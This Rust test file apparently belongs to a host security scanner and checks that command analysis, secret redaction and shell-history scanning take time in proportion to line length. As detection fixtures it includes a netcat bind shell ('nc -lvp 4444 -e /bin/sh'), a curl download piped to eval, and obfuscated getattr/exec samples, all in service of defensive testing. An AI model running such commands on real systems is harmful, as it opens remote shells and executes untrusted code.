//! A line can be as long as the file it is in (a shell history is read up to 4 MiB), and an ordinary
//! user writes it. The analysis of one line must take time in proportion to its length, so that such
//! a line cannot run the nightly scan into its time limit.

use crate::cpu::{cpu_of, grows_linearly, least_of};
use scanner::config::Config;
use scanner::modules::common::analyze_command;
use std::time::Duration;

/// Patterns that a line may repeat, each a trap for a search that starts over at every place.
const PATTERNS: [&str; 13] = [
    "nc ",
    "nc -",
    "$(",
    "<(",
    "`",
    "--password ",
    "-p",
    "a|",
    "' ",
    "\\x",
    "sh -c ",
    "curl ",
    "://discord.com/api/webhooks/1/a,",
];

/// The pattern repeated to `share` of the size (4 MiB, or LONG_LINE_KIB).
fn long(pattern: &str, share: usize) -> String {
    let size: usize = std::env::var("LONG_LINE_KIB").ok().and_then(|v| v.parse().ok()).unwrap_or(4096);
    pattern.repeat(size * 1024 / share / pattern.len())
}

/// The patterns whose line took more than 15 s of processor time, or more than three times as long
/// as a line of half the length (a search that starts over at every place takes four times as long).
/// The 15 s leave room for a slower or busier machine (a CI runner took 6 s for `a|`, which takes
/// 4.4 s here); a search that starts over at every place still fails, by the growth.
/// Each length is measured three times and the least taken, three more when it seems to grow: one
/// slow run is no slow search.
fn too_slow(work: impl Fn(&str)) -> Vec<String> {
    let mut slow = Vec::new();
    for pattern in PATTERNS {
        let (short, full) = (long(pattern, 2), long(pattern, 1));
        let (half, took) = least_of(|| work(&short), || work(&full));
        eprintln!("{pattern:?}: {took:?} (half the length: {half:?})");
        if took > Duration::from_secs(15) || !grows_linearly(half, took) {
            slow.push(format!("{pattern:?}: {took:?}, half the length {half:?}"));
        }
    }
    slow
}

#[test]
fn a_line_of_4_mib_is_analyzed_in_a_few_seconds() {
    let cfg = Config::default();
    let slow = too_slow(|line| {
        analyze_command(line, &cfg);
    });
    assert!(slow.is_empty(), "too slow: {slow:?}");
}

#[test]
fn hiding_secrets_in_a_line_of_4_mib_takes_a_few_seconds() {
    let slow = too_slow(|line| {
        scanner::redact::text(line);
    });
    assert!(slow.is_empty(), "too slow: {slow:?}");
}

#[test]
fn what_is_left_of_a_long_line_is_noted_and_netcat_is_still_found_in_the_part_that_is_analyzed() {
    scanner::cutshort::take_cut_short();
    let line = format!("nc -lvp 4444 -e /bin/sh; {}", "x ".repeat(scanner::modules::common::ANALYZED_LINE));
    let issues = analyze_command(&line, &Config::default());
    assert!(issues.iter().any(|i| i.reason.starts_with("netcat with -e")), "{issues:?}");
    let notes = scanner::cutshort::take_cut_short();
    assert!(notes.iter().any(|n| n.contains("analyzed only in its first 1048576 bytes")), "{notes:?}");
    // a line within the limit leaves no note
    analyze_command("nc -l 4444", &Config::default());
    assert!(scanner::cutshort::take_cut_short().is_empty());
}

/// The processor time `work` takes for a text of `kib` KiB made by `make`, and for one twice as long.
fn twice(kib: usize, make: &dyn Fn(usize) -> String, work: &dyn Fn(&str)) -> (Duration, Duration) {
    let time = |size: usize| {
        let text = make(size * 1024);
        cpu_of(|| work(&text)).0
    };
    // once to warm up, so that the first measure is not the slower one for that reason
    time(kib / 4);
    (time(kib), time(2 * kib))
}

/// Twice the length takes about twice the time, not four times, and never long. The growth is
/// what catches a search that starts over at every place; the fixed 15 s only leave room for a
/// slower or busier machine (a CI runner took 5.0 s for the history of 2 MiB that takes 2.3 s
/// here), as in [`too_slow`].
fn grows_in_proportion(what: &str, kib: usize, make: &dyn Fn(usize) -> String, work: &dyn Fn(&str)) {
    let (one, two) = twice(kib, make, work);
    eprintln!("{what}: {kib} KiB {one:?}, {} KiB {two:?}", 2 * kib);
    assert!(two < one * 3 + Duration::from_millis(300), "{what}: {one:?} for {kib} KiB, {two:?} for twice that");
    assert!(two < Duration::from_secs(15), "{what}: {two:?} for {} KiB", 2 * kib);
}

/// Variables set from a download (`a1=$(wget);a2=$(wget);...`), then a command of many words.
fn saved_downloads(size: usize) -> String {
    let mut line = String::new();
    let mut n = 0;
    while line.len() < size / 2 {
        line.push_str(&format!("a{n}=$(wget);"));
        n += 1;
    }
    line.push_str("echo");
    while line.len() < size {
        line.push_str(" b");
    }
    line
}

fn repeated(pattern: &'static str) -> impl Fn(usize) -> String {
    move |size| pattern.repeat(size / pattern.len())
}

#[test]
fn many_variables_set_from_downloads_are_looked_up_in_proportion() {
    let cfg = Config::default();
    grows_in_proportion("a1=$(wget);... echo b b b", 128, &saved_downloads, &|line| {
        analyze_command(line, &cfg);
    });
    // what is found is as before: a saved download that is run
    assert!(scanner::modules::common::analyze_command("x=$(curl -s http://192.0.2.1/a); eval \"$x\"", &cfg)
        .iter()
        .any(|i| i.reason.contains("download")));
}

#[test]
fn escaped_quotes_after_options_are_hidden_in_proportion() {
    grows_in_proportion(" -\\\" repeated", 256, &repeated(" -\\\""), &|line| {
        scanner::redact::text(line);
    });
    // a quoted value still ends where it did, and a secret in it is still hidden
    let hidden = scanner::redact::text("mysql --password=\"a \\\" b\" -u root");
    assert!(!hidden.contains("a \\\" b"), "{hidden}");
    assert!(hidden.ends_with(" -u root"), "{hidden}");
}

#[test]
fn nested_getattr_calls_are_read_in_proportion() {
    use scanner::modules::persistence::pycode::dangers;
    grows_in_proportion("getattr( repeated", 256, &repeated("getattr("), &|source| {
        dangers(source);
    });
    // many lines with findings: each is said once, in proportion too
    grows_in_proportion("a finding on every line", 256, &repeated("exec(x)\n"), &|source| {
        dangers(source);
    });
    let found = dangers("import os\ngetattr(os, 'sys' + 'tem')('id')\ngetattr(__builtins__, 'exec')(x)\n");
    assert!(found.contains(&(1, "picks what it uses while running")), "{found:?}");
    assert!(found.contains(&(2, "runs text as code")), "{found:?}");
}

#[test]
fn combined_patterns_are_analyzed_and_hidden_in_proportion() {
    let cfg = Config::default();
    for pattern in
        ["a=$(wget); -\\\" getattr(", "nc $(curl) -\\\" ", "' -\\\" `wget` a|", "--password \"$(", "<(wget) $a ${a} "]
    {
        grows_in_proportion(pattern, 128, &repeated(pattern), &|line| {
            analyze_command(line, &cfg);
            scanner::redact::text(line);
        });
    }
}

#[test]
fn many_secret_values_in_json_are_hidden_in_proportion() {
    grows_in_proportion("{\"password\":\"x\"} repeated", 1024, &repeated("{\"password\":\"x\"}"), &|line| {
        scanner::redact::text(line);
    });
    grows_in_proportion("{\\\"token\\\":\\\"x\\\"} repeated", 1024, &repeated("{\\\"token\\\":\\\"x\\\"}"), &|line| {
        scanner::redact::text(line);
    });
    // every value is hidden, and what lies between them is kept
    let hidden = scanner::redact::text("{\"password\":\"one\",\"user\":\"anna\",\"token\":\"two\"}");
    assert!(!hidden.contains("one") && !hidden.contains("two"), "{hidden}");
    assert!(hidden.contains("\"user\":\"anna\"") && hidden.ends_with("\"}"), "{hidden}");
}

/// A shell history of `size` bytes of different suspicious commands.
fn suspicious_history(size: usize) -> String {
    let mut text = String::new();
    let mut n = 0;
    while text.len() < size {
        text.push_str(&format!("chattr +i /tmp/f{n}\n"));
        n += 1;
    }
    text
}

/// The PERS-HISTORY finding of a scan of a made-up computer whose root has this history.
fn history_finding(history: &str) -> scanner::finding::Finding {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    std::fs::create_dir_all(root.join("etc")).expect("etc");
    std::fs::create_dir_all(root.join("root")).expect("root");
    std::fs::write(root.join("etc/passwd"), "root:x:0:0::/root:/bin/bash\n").expect("passwd");
    std::fs::write(root.join("root/.bash_history"), history).expect("history");
    let opts =
        scanner::ScanOptions { modules: vec![scanner::ModuleId::Persistence], ..scanner::ScanOptions::default() };
    let report = scanner::run_scan(&scanner::SysRoot::new(root), &Config::default(), &opts, &|_| {});
    report.findings.into_iter().find(|f| f.rule == "PERS-HISTORY").expect("a history finding")
}

#[test]
fn a_history_of_many_different_suspicious_commands_is_read_in_proportion() {
    grows_in_proportion("chattr +i /tmp/fN, all different", 512, &suspicious_history, &|history| {
        history_finding(history);
    });
    // every one is counted, and the finding says how many it does not list
    let found = history_finding(&suspicious_history(256 * 1024));
    let count: usize = found.title.split_whitespace().next().and_then(|n| n.parse().ok()).expect("a count");
    assert!(count > 10_000, "{}", found.title);
    assert!(found.subjects.len() < 2000, "{} subjects", found.subjects.len());
    assert!(found.subjects.iter().any(|s| s.contains("more not listed")), "{:?}", found.subjects.last());
}

#[test]
fn words_of_many_name_value_pairs_are_hidden_in_proportion() {
    for pattern in ["a=b,password=x&", "A=B=C=", "x;y=1;token=z?", "--set=db.password=q "] {
        let pattern: &'static str = pattern;
        grows_in_proportion(pattern, 512, &repeated(pattern), &|line| {
            scanner::redact::text(line);
        });
    }
}
